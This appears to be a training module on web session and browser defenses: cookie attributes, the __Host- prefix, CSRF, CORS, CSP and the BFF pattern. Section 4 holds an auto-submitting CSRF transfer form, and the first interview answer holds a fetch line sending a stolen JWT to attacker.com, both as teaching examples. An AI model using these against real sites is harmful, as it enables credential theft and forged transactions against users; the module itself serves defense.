# Module 05 — Web Sessions, Cookie Security & Browser Defense Architecture

The web browser is an adversarial, multi-origin execution environment. A single client instance routinely executes untrusted third-party JavaScript, renders untrusted iframes, and communicates across origin boundaries. Securing web applications requires deep mastery of the browser security model: the Same-Origin Policy (SOP), stateful session management, cookie security attributes, cookie prefix defenses (`__Host-`), Cross-Site Request Forgery (CSRF) mechanics, Content Security Policy (CSP Level 3), Fetch Metadata headers, and token containment via the Backend-For-Frontend (BFF) pattern (RFC 10017).

---

## 1. The Same-Origin Policy (SOP) & Browser Isolation

The foundation of web security is the **Same-Origin Policy (SOP)**. Two URLs share the same origin if and only if their **Scheme**, **Host**, and **Port** are strictly identical:

$$\text{Origin} = (\text{Scheme}, \text{Host}, \text{Port})$$

| Target URL Comparison against `https://api.example.com:443/v1` | Same Origin? | Reason |
| :-- | :-: | :-- |
| `https://api.example.com/v1/users` | **YES** | Same scheme (https), host (`api.example.com`), and default port (443). |
| `http://api.example.com/v1` | **NO** | Scheme mismatch (`http` vs `https`). |
| `https://auth.example.com/v1` | **NO** | Host mismatch (`auth` vs `api`). |
| `https://api.example.com:8443/v1` | **NO** | Port mismatch (`8443` vs `443`). |

Under the SOP:

- Origin A can embed resources from Origin B (images via `<img>`, scripts via `<script>`, stylesheets via `<link>`).
- Origin A can submit data to Origin B via `<form action="...">`.
- **Origin A CANNOT read the HTTP response contents or access the DOM/LocalStorage of Origin B via JavaScript (`fetch`, `XMLHttpRequest`) unless Origin B explicitly grants permission via Cross-Origin Resource Sharing (CORS).**

---

## 2. Stateful Sessions vs Stateless Tokens

```mermaid
flowchart TD
    subgraph Stateful["Stateful Server-Side Sessions"]
        ClientA["Browser"] -->|"Cookie: sessionId=xyz"| ServerA["Web Server"]
        ServerA -->|"Read State"| Store[("Redis / DB Session Store<br/>{ xyz: { userId: 42, role: 'admin' } }")]
    end

    subgraph Stateless["Stateless Client-Side Tokens (JWT)"]
        ClientB["Browser"] -->|"Header: Bearer eyJhbGciOi..."| ServerB["Web Server"]
        ServerB -->|"Cryptographic Signature Check"| Verify["Local CPU Verification<br/>(No Database Lookup)"]
    end
```

### The Architectural Trade-Off

- **Stateful Sessions**: The server generates a high-entropy random identifier (e.g. 128-bit CSPRNG token) stored in an HTTP-only cookie. User state resides in a centralized server-side data store (Redis).
  - _Advantage_: **Immediate Revocation**. If an account is suspended or logged out, deleting the session record in Redis invalidates the session instantly across all devices.
  - _Disadvantage_: Centralized state lookup latency on every API request; requires a shared cache cluster.
- **Stateless Tokens (JWT)**: User state and claims are cryptographically signed and stored in the client's token.
  - _Advantage_: Horizontal scaling with zero database lookups; services verify signatures locally using public keys.
  - _Disadvantage_: **Revocation Impossibility**. Once minted, a JWT remains valid until its `exp` timestamp arrives. Emergency revocation requires managing complex distributed denylists, which negates the stateless benefit.

### Session Fixation & Privilege Rotation

In a **Session Fixation Attack**, an attacker obtains a valid session identifier from the application (e.g. `sessionId = FIX123`), tricks a victim into authenticating with that pre-allocated session ID (via an email link or cookie tossing), and then uses `FIX123` to hijack the victim's authenticated state.

- **Mandatory Defense**: The application must destroy the existing session identifier and generate a **completely new, cryptographically random session ID immediately upon any successful login or privilege transition**.

---

## 3. Cookie Security Attributes & The `__Host-` Prefix

Cookies are transmitted automatically by the browser with every outgoing HTTP request matching the cookie's domain and path. Hardening cookies requires four essential attributes:

1. **`Secure`**: Directs the browser to transmit the cookie **only over encrypted TLS (HTTPS)** connections. Prevents packet sniffers from capturing session cookies over insecure Wi-Fi.
2. **`HttpOnly`**: Blocks client-side JavaScript (`document.cookie`) from reading the cookie. If an application suffers a Cross-Site Scripting (XSS) vulnerability, an attacker cannot exfiltrate an `HttpOnly` session cookie via script.
3. **`SameSite`**: Dictates whether the cookie is transmitted on cross-site requests:
   - `SameSite=Strict`: The cookie is sent **only** on requests originating from the exact same site. Clicking a link from an external email or site to the application strips the cookie.
   - `SameSite=Lax` (Modern Browser Default): The cookie is withheld on cross-site sub-resource requests (`<img>`, `<iframe>`, `fetch`), but transmitted on "safe" top-level cross-site navigations (clicking a link `<a href="...">`).
   - `SameSite=None`: The cookie is sent on all cross-site requests; **strictly requires the `Secure` flag**.
4. **CHIPS (`Partitioned`)**: Cookies Having Independent Partitioned State. Partitions the cookie store by top-level site, preventing cross-site tracking in embedded iframes while preserving functionality in third-party widgets.

### Cookie Tossing & The `__Host-` Cookie Prefix (RFC 6265bis)

By default, a parent domain (`example.com`) or sibling subdomain (`attacker.example.com`) can overwrite cookies for other subdomains (`app.example.com`). In a multi-tenant or shared subdomain environment, a compromised sibling subdomain can inject a forged session cookie ("Cookie Tossing").

RFC 6265bis standardizes the **`__Host-` Prefix**: If a cookie name begins with `__Host-` (e.g. `Set-Cookie: __Host-sessionId=xyz; ...`), the browser will **reject** the cookie unless it satisfies all three conditions:

1. It is set over HTTPS with the **`Secure`** flag.
2. It has **`Path=/`** (covering the entire origin).
3. It **omits the `Domain` attribute** entirely (pinning the cookie exclusively to the exact originating hostname and preventing inheritance by subdomains).

---

## 4. Cross-Site Request Forgery (CSRF) & Defensive Architecture

In a **Cross-Site Request Forgery (CSRF)** attack, an authenticated user visits a malicious website (`evil.com`). `evil.com` includes an HTML form targeting the user's banking API:

```html
<form action="https://bank.example.com/transfer" method="POST">
  <input type="hidden" name="amount" value="10000" />
  <input type="hidden" name="to" value="attacker" />
</form>
<script>
  document.forms[0].submit();
</script>
```

Because the browser automatically attaches all ambient cookies for `bank.example.com`, the bank's server executes the transfer under the victim's session.

```mermaid
sequenceDiagram
    autonumber
    actor User as Victim User
    participant Evil as Malicious Site (evil.com)
    participant Bank as Bank API (bank.example.com)

    User->>Bank: Authenticated Session Established (Cookie: session=ABC)
    User->>Evil: Visits evil.com
    Evil->>Bank: Hidden Form POST /transfer (Browser attaches Cookie: session=ABC!)
    Bank->>Bank: Validates session=ABC (Executes Unauthorized Transfer!)
    Bank-->>Evil: 200 OK Transfer Complete
```

### Why `SameSite=Lax` is Not a Complete CSRF Defense

Many developers falsely believe modern browsers' `SameSite=Lax` default renders CSRF defenses obsolete. This is dangerous for three reasons:

1. **GET Requests with Side-Effects**: `SameSite=Lax` permits top-level navigations. If an API poorly implements state changes via `GET` (`GET /delete?id=10`), clicking a link on `evil.com` executes the action with ambient cookies.
2. **Chrome's 2-Minute Lax+POST Window**: Chromium allows cookies to be sent on cross-site POST requests within 120 seconds of cookie creation without a top-level user gesture ("Lax-allowing-unsafe").
3. **Same-Site Sibling Takeover**: Two subdomains (`app.example.com` and `blog.example.com`) share the same registrable site (`example.com`). `SameSite` treats traffic between them as same-site, allowing a vulnerability on the blog to execute CSRF against the core app.

### True Defense: Anti-CSRF Synchronizer Tokens & Custom Headers

- **Synchronizer Token Pattern**: The server generates a unique, cryptographically random, per-session anti-CSRF token. The token is embedded into forms or HTML meta tags. On state-changing requests (`POST`, `PUT`, `DELETE`), the server rejects requests unless the submitted token matches the server-side session token.
- **Custom Header Checking**: Automated AJAX applications require client JavaScript to attach a custom HTTP header (e.g. `X-Requested-With: XMLHttpRequest` or `X-CSRF-Token: ...`). Because cross-origin `<form>` submissions cannot inject custom headers without triggering a preflight CORS check, simple custom header presence proves the request originated from authorized client script.

---

## 5. Cross-Origin Resource Sharing (CORS) Demystified

**CORS is NOT a security mechanism to protect backend APIs.** It is a mechanism that allows a server to **relax** the browser's default Same-Origin Policy.

When client script on `https://frontend.com` attempts to fetch data from `https://api.backend.com`:

1. For "simple" requests (standard GET/POST with simple headers), the browser sends the request immediately, appending the `Origin: https://frontend.com` header. The browser inspects the response: if `Access-Control-Allow-Origin` is missing or does not match `frontend.com`, the browser hides the response from JavaScript and throws a CORS error. (Note: the backend _still processed the request_!).
2. For "non-simple" requests (custom headers, JSON `Content-Type: application/json`, `PUT`/`DELETE`), the browser dispatches an automatic **Preflight `OPTIONS`** request first:
   ```http
   OPTIONS /api/data HTTP/1.1
   Host: api.backend.com
   Origin: https://frontend.com
   Access-Control-Request-Method: POST
   Access-Control-Request-Headers: authorization, content-type
   ```
3. If the server replies authorizing the origin and headers, the browser executes the actual request.

```mermaid
sequenceDiagram
    autonumber
    actor Browser as Browser Client (frontend.com)
    participant API as API Server (api.backend.com)

    Browser->>API: OPTIONS /resource (Preflight: Origin: frontend.com)
    API-->>Browser: 204 No Content (Access-Control-Allow-Origin: frontend.com)
    Browser->>API: POST /resource (Actual Request with Authorization)
    API-->>Browser: 200 OK (JSON Response)
```

### Critical CORS Misconfigurations

- **Origin Reflection**: A backend blindly reading the incoming `Origin` header and echoing it back in `Access-Control-Allow-Origin: <Origin>` with `Access-Control-Allow-Credentials: true`. This allows any malicious website on the internet (`evil.com`) to read authenticated user data!
- **Null Origin Trust**: Reflecting `Access-Control-Allow-Origin: null`. Sandboxed iframes and local files send `Origin: null`, allowing an attacker to bypass domain filters.

---

## 6. Content Security Policy (CSP Level 3) & Fetch Metadata

**Content Security Policy (CSP)** is an HTTP response header that restricts the resources (scripts, styles, images, iframes) that the browser is permitted to load and execute, providing the ultimate defense-in-depth against Cross-Site Scripting (XSS).

### Legacy CSP vs Modern Nonce-Based Strict CSP

Historical CSP relied on domain allowlists (`script-src 'self' https://cdn.example.com`). Allowlists are brittle and consistently bypassed via JSONP endpoints or hosted script gadgets on the CDN.

**Modern CSP Level 3** uses **Cryptographic Nonces** and `'strict-dynamic'`:

```http
Content-Security-Policy: script-src 'nonce-rAnd0m123' 'strict-dynamic'; object-src 'none'; base-uri 'none';
```

- The server generates a fresh CSPRNG nonce (`nonce-rAnd0m123`) on every HTTP response.
- Only `<script nonce="rAnd0m123">` tags possessing the exact matching nonce can execute.
- `'strict-dynamic'` allows legitimately loaded scripts to dynamically create new script elements without requiring explicit nonces for child bundles.
- Injected inline scripts (`<script>alert(1)</script>`) lack the secret nonce and are immediately blocked by the browser.

### Fetch Metadata Headers (Sec-Fetch-*)

Modern browsers add HTTP headers that describe the origin of the request. A script in a page cannot change them. Browsers send them only to trustworthy URLs, which means HTTPS or localhost:

- `Sec-Fetch-Site`: `same-origin`, `same-site`, `cross-site`, or `none`.
- `Sec-Fetch-Mode`: `cors`, `navigate`, `nested-navigate`, `no-cors`.
- `Sec-Fetch-Dest`: `document`, `image`, `script`, `empty`.

A server can use them for a CSRF defense without tokens. Accept a state-changing request only from the own origin:

```typescript
if (!['GET', 'HEAD', 'OPTIONS'].includes(req.method)) {
  const site = req.headers['sec-fetch-site'];
  const origin = req.headers.origin;
  const allowed =
    site !== undefined
      ? site === 'same-origin' || site === 'none' // none: started by the user, not by a page
      : origin === undefined || origin === OWN_ORIGIN; // no Fetch Metadata
  if (!allowed) return res.status(403).json({ error: 'Request of another origin rejected' });
}
```

Two shortcuts make this check weaker:

- **Rejecting only `cross-site`** accepts `same-site`, so a taken-over subdomain such as `blog.example.com` can still send the request. `SameSite` cookies do not stop it either (§4). If another subdomain must call this API, allow its exact origin and not the whole site.
- **Accepting every request without the header** leaves out old browsers and pages without HTTPS, because browsers send these headers only to trustworthy URLs. Compare `Origin` in this case. If both headers are missing, the check assumes a client that is not a browser and has no cookies of a victim. A very old browser, or a proxy that removes headers, breaks this assumption. If you must support them, require a CSRF token too (§4).

The check does not help when a `GET` changes data, and it does not stop XSS, because an injected script has the own origin.

**PCI-DSS v4.0 Requirement 6.4.3** applies the same integrity discipline to payment pages: every script executed in the consumer's browser must be inventoried, authorized with a documented business justification, and integrity-verified (for example with Subresource Integrity (SRI) hashes or CSP nonces) to detect unauthorized script modification and prevent web-skimming (Magecart) attacks.

---

## 7. Token Storage in Clients: The BFF Pattern (RFC 10017)

Storing sensitive OAuth access tokens or refresh tokens in browser `localStorage` or `sessionStorage` is an architectural anti-pattern: any Cross-Site Scripting (XSS) vulnerability anywhere on the origin allows an attacker to execute `localStorage.getItem("token")` and exfiltrate credentials.

### The Backend-For-Frontend (BFF) Pattern (RFC 10017)

To achieve complete token containment, RFC 10017 standardizes the **Backend-For-Frontend (BFF)** pattern (Token-Mediating Backend):

```mermaid
flowchart LR
    Browser["Browser SPA<br/>(React / Vue / Solid)"]

    subgraph BFFNode["Backend-For-Frontend (BFF Gateway)"]
        CookieHandler["Cookie Engine<br/>(__Host-Session Cookie)"]
        TokenStore["Encrypted Token Vault<br/>(OAuth Access &amp; Refresh Tokens)"]
    end

    ResourceServer["Downstream API Services<br/>(Resource Servers)"]

    Browser <-->|"HTTPS with __Host-HttpOnly Cookie"| CookieHandler
    CookieHandler <--> TokenStore
    BFFNode <-->|"Bearer Access Token (DPoP / mTLS)"| ResourceServer
```

1. The Single Page Application (SPA) communicates only with its local BFF gateway over HTTPS.
2. The browser never receives or stores raw OAuth access or refresh tokens. It receives only an encrypted, `HttpOnly`, `SameSite=Strict`, `__Host-` session cookie.
3. When the browser issues a request, the BFF terminates the session cookie, retrieves the corresponding access token from server-side memory, and forwards the request to downstream microservices with a Bearer or DPoP-bound token.
4. If an XSS vulnerability occurs in the SPA, the attacker cannot steal the underlying OAuth tokens or achieve persistent account takeover.

---

## 8. Then vs Now: Evolution of Browser Security Architecture

| Security Dimension | Historical Paradigm (Then) | Modern Production Architecture (Now) |
| :-- | :-- | :-- |
| **Token Storage** | Storing JWTs and Refresh Tokens in `localStorage`. | **Backend-For-Frontend (BFF)** with `__Host-HttpOnly` cookies (RFC 10017). |
| **Cookie Isolation** | Standard cookies vulnerable to subdomain cookie tossing. | **`__Host-` Prefix Cookies** strictly pinned to exact host. |
| **CSRF Defense** | Relying solely on `SameSite=Lax`. | **Custom Headers + Fetch Metadata (`Sec-Fetch-Site`) + Anti-CSRF Tokens**. |
| **XSS Defense** | Complex HTML regex sanitization filters. | **CSP Level 3 (`'nonce-...' 'strict-dynamic'`)** & **Trusted Types API**. |
| **CORS Policy** | Reflecting incoming `Origin` to "make it work". | **Strict Domain Allowlist Verification**; never reflecting unvalidated origins. |

---

<!-- algorithm: SERIALIZE_HOST_COOKIE lib=../examples/lib/05-sessions.ts#serializeCookie -->

## Algorithm: Cookie Hardening and CSRF Verification

Implementation: [`examples/lib/05-sessions.ts`](../examples/lib/05-sessions.ts) and [`examples/lib/05-csrf-token-store.ts`](../examples/lib/05-csrf-token-store.ts).

```text
SERIALIZE_HOST_COOKIE(opts)
1  if name starts with "__Host-" then
2      if not opts.secure then return INVALID("requires Secure")
3      if opts.domain is present then return INVALID("forbids Domain")
4      if opts.path ≠ "/" then return INVALID("requires Path=/")
5  parts ← [name=value]
6  append Secure, HttpOnly, SameSite, Path, Domain when present
7  return VALID(join(parts, "; "))
// invariant: every accepted __Host- cookie is Secure, Path=/, and host-only
```

The prefix checks run before serialization, so an invalid `__Host-` cookie never yields a `Set-Cookie` header and cannot be inherited by sibling subdomains.

<!-- algorithm: VERIFY_CSRF_TOKEN lib=../examples/lib/05-csrf-token-store.ts#CSRFTokenStore -->

```text
VERIFY_CSRF_TOKEN(store, sessionId, submitted)
1  expected ← store.sessions[sessionId]
2  if expected = NIL then return FALSE
3  if length(submitted) ≠ length(expected) then return FALSE
4  // invariant: comparison touches every byte without early exit
5  return constantTimeEqual(submitted, expected)
```

The lookup binds the token to one session, length rejection prevents out-of-bounds timing, and constant-time equality avoids leaking the expected token byte-by-byte.

**Complexity:** Cookie serialization is $O(1)$ in the number of attributes; token verification is $O(1)$ expected-length characters with a constant-time pass over the token length.

**Optimizations:** Checking the `__Host-` invariants before building the header avoids string assembly on rejected input; comparing fixed-length 32-byte hex tokens lets the constant-time comparator run in one pass, at the cost of rejecting malformed tokens by length before the comparator (a length check that reveals only length, not token content).

## Study Cases: Common Failure Modes vs. Production Practice

**Case 1: Premature removal of CSRF tokens after enabling SameSite=Lax**

- **Naive assumption / failure mode:** Dropping synchronizer tokens because the browser default is `SameSite=Lax`, treating all state-changing requests as protected.
- **Mechanism and observable signal:** A top-level cross-site navigation or a newly created cookie within the Lax+POST window reaches a state-changing endpoint with the session cookie; audit logs show a successful mutation with a cross-site `Sec-Fetch-Site` value.
- **Production practice and trade-off:** Keep Fetch Metadata rejection and synchronizer tokens for unsafe methods regardless of SameSite, and require idempotent GET; the trade-off is per-session token storage and client plumbing versus protection against subdomain and navigation-based CSRF.

**Case 2: Browser cache of an authenticated JSON profile under a static-looking path**

- **Naive assumption / failure mode:** Relying on authentication alone to keep responses private while a CDN caches URLs ending in `.css` or `.js`.
- **Mechanism and observable signal:** A path like `/api/v1/user/settings/profile.css` is routed by the origin to the authenticated profile handler, but the edge treats the extension as static and stores the response; the same URL without cookies returns the authenticated user's JSON.
- **Production practice and trade-off:** Mandate `Cache-Control: no-store` on authenticated responses and reject static-extension suffixes on dynamic routes; the trade-off is lower cache hit rate for API responses versus preventing cross-user data exposure at the edge.

## Expert and Niche Boundary Cases

- **`__Host-` cookie with Domain or wrong Path — Trigger:** A script sets `__Host-session` with a Domain attribute, without Secure, or with `Path=/app`. **Observable signal:** Serialization returns invalid with the specific prefix violation and emits no header. **Blast radius:** If accepted, a sibling subdomain could toss an attacker-controlled session cookie into the parent domain. **Decision/containment rule:** Reject invalid prefixed cookies at issuance and validate prefix invariants in tests whenever cookie serialization changes. Proof: [`../examples/05-session-and-cookie-security.test.ts`](../examples/05-session-and-cookie-security.test.ts) › `"enforces strict RFC 6265bis __Host- cookie prefix validation rules"` — asserts a valid host cookie and rejection of Domain, missing Secure, and non-root Path variants.
- **State-changing request from a sibling subdomain — Trigger:** A POST reaches an endpoint with `Sec-Fetch-Site: same-site`, sent by a taken-over sibling subdomain. **Observable signal:** The guard returns `allow: false`, while a same-origin POST and a cross-site GET remain allowed. **Blast radius:** Without the guard, the sibling could trigger state changes with the victim's ambient cookie. **Decision/containment rule:** Reject unsafe methods from every other origin at the edge but keep safe GET/HEAD available for navigation. Proof: [`../examples/05-session-and-cookie-security.test.ts`](../examples/05-session-and-cookie-security.test.ts) › `"rejects a POST from a sibling subdomain, which SameSite cookies do not stop"` — asserts that the guard denies the same-site POST.
- **Synchronizer token for an unknown or tampered session — Trigger:** A submitted CSRF token is paired with an unknown session id, or differs from the stored token for a valid session. **Observable signal:** Verification returns false for the unknown session and for the tampered token and true only for the exact stored token. **Blast radius:** A token accepted without a matching session would allow a forged state-changing request from another session. **Decision/containment rule:** Bind every token to a server-side session and compare in constant time after length checks. Proof: [`../examples/05-session-and-cookie-security.test.ts`](../examples/05-session-and-cookie-security.test.ts) › `"verifies Anti-CSRF Synchronizer tokens with constant-time equality"` — asserts true for the issued token and false for a tampered token and an unknown session.

## Continuity

- **Previous module:** [Module 04: Public Key Infrastructure, X.509 & Mutual TLS (mTLS)](04-pki-x509-and-mtls.md) — establishes transport identity over which browser sessions run.
- **Next module:** [Module 06: OAuth 2.1 Core Protocol & The RFC 9700 Security BCP](06-oauth-2-1-core.md) — replaces password forms with delegated authorization.
- **Study path:** [STUDY-PATH.md](../STUDY-PATH.md#2-mastery-ladder) — Stop 2 (Identity, Tokens & PKI); the browser-defense layer beneath OAuth/OIDC token custody.
- **Cross-track ownership:** [networking · Module 10 §1: Specification Architecture: Semantics vs. Wire Framing](../../networking/modules/10-http-1-1-and-http-2.md#1-specification-architecture-semantics-vs-wire-framing) owns HTTP semantics and wire framing; this track owns cookie-prefix enforcement, CSRF defenses, CORS relaxation rules, CSP, and the BFF token-containing architecture.

## Interview Drill

<details><summary>1. A frontend developer insists: "We don't need cookies or CSRF protection because we store our JWTs in `localStorage` and send them via `Authorization: Bearer` headers." What are the critical trade-offs and vulnerabilities of this decision?</summary>

Storing tokens in `localStorage` eliminates traditional CSRF attacks (because browsers do not attach `localStorage` automatically across origins). However, it introduces a vastly more dangerous vulnerability: **Trivial XSS Token Exfiltration**. Any JavaScript executing on the origin (via an injection vulnerability, compromised npm dependency, or malicious third-party script) has unrestricted access to `localStorage`. An attacker executes: `fetch('https://attacker.com/steal?token=' + localStorage.getItem('jwt'))` and permanently captures the user's credentials. Furthermore, `localStorage` provides zero scoping mechanisms: it ignores the `Secure` flag (accessible over plaintext HTTP if mixed content occurs) and cannot be marked `HttpOnly`. The modern architecture is the **Backend-For-Frontend (BFF)** pattern, keeping tokens in server-side storage and using `__Host-HttpOnly` cookies.
</details>

<details><summary>2. Why does the `__Host-` cookie prefix require omitting the `Domain` attribute, and what attack does this prevent?</summary>

When a cookie specifies a `Domain` attribute (e.g. `Set-Cookie: name=val; Domain=example.com`), the cookie is automatically inherited by all subdomains (`foo.example.com`, `bar.example.com`). Furthermore, RFC 6265 allows sibling subdomains to set cookies for the parent domain. In a **Cookie Tossing Attack**, an attacker who compromises a lower-security sibling subdomain (`user-blog.example.com`) injects a forged cookie for `example.com`. When the user navigates to the secure banking app (`bank.example.com`), the browser sends both cookies, creating session confusion. Omitting the `Domain` attribute instructs the browser to pin the cookie **strictly and exclusively to the exact hostname that set it**. Combined with the `Secure` flag and `Path=/`, the `__Host-` prefix guarantees that no parent or sibling subdomain can overwrite or shadow the session cookie.
</details>

<details><summary>3. Explain how Fetch Metadata headers (`Sec-Fetch-Site`) allow an API server to prevent CSRF without managing per-session synchronizer tokens.</summary>

Fetch Metadata headers are generated directly by the browser's network stack and cannot be overridden by JavaScript or malicious forms. For each request to a trustworthy URL (HTTPS or localhost), the browser includes `Sec-Fetch-Site` with `same-origin`, `same-site`, `cross-site`, or `none`. When receiving a state-changing API request (`POST`, `PUT`, `DELETE`), the server simply inspects `req.headers['sec-fetch-site']`. It accepts `same-origin` and `none` (started by the user) and rejects the rest with HTTP 403. `same-site` must be rejected too, because a taken-over sibling subdomain sends it. If the header is missing, the server compares `Origin`. The certainty comes from the browser and not from cryptography: a program outside a browser can send any value, but it does not have the cookies of the victim.
</details>

<details><summary>4. Why does configuring `Access-Control-Allow-Origin: *` fail to work when client requests include `credentials: "include"`?</summary>

The W3C CORS specification explicitly forbids the wildcard `*` from being used when credentials (cookies, HTTP authentication, or client TLS certificates) are enabled. If the browser allowed `Access-Control-Allow-Origin: *` with credentials, any malicious website on the internet could issue an asynchronous `fetch('https://bank.com/account', { credentials: 'include' })` and read the user's private financial records. When credentials are included, the server must explicitly respond with a specific, validated origin: `Access-Control-Allow-Origin: https://trusted.example.com` `Access-Control-Allow-Credentials: true` If the server returns `*`, the browser halts and throws a CORS security error without exposing the response data.
</details>

<details><summary>5. What is the difference between a Nonce-based Content Security Policy and a Domain-based Allowlist, and why is the domain allowlist considered obsolete?</summary>

- **Domain Allowlist** (`script-src 'self' cdn.example.com`): Authorizes scripts based on the domain from which they are loaded. It is obsolete because attackers easily bypass it using "script gadgets" on the allowed domain (e.g. an outdated Angular/jQuery library on the CDN, or an open JSONP callback endpoint that reflects user input).
- **Nonce-based CSP** (`script-src 'nonce-random' 'strict-dynamic'`): Authorizes scripts based on a per-request cryptographically random nonce generated by the server. Even if an attacker injects `<script src="https://cdn.example.com/exploit.js">` or inline `<script>alert(1)</script>`, the browser refuses to execute it because the attacker cannot guess the secret 128-bit nonce generated for that specific HTTP response.

</details>
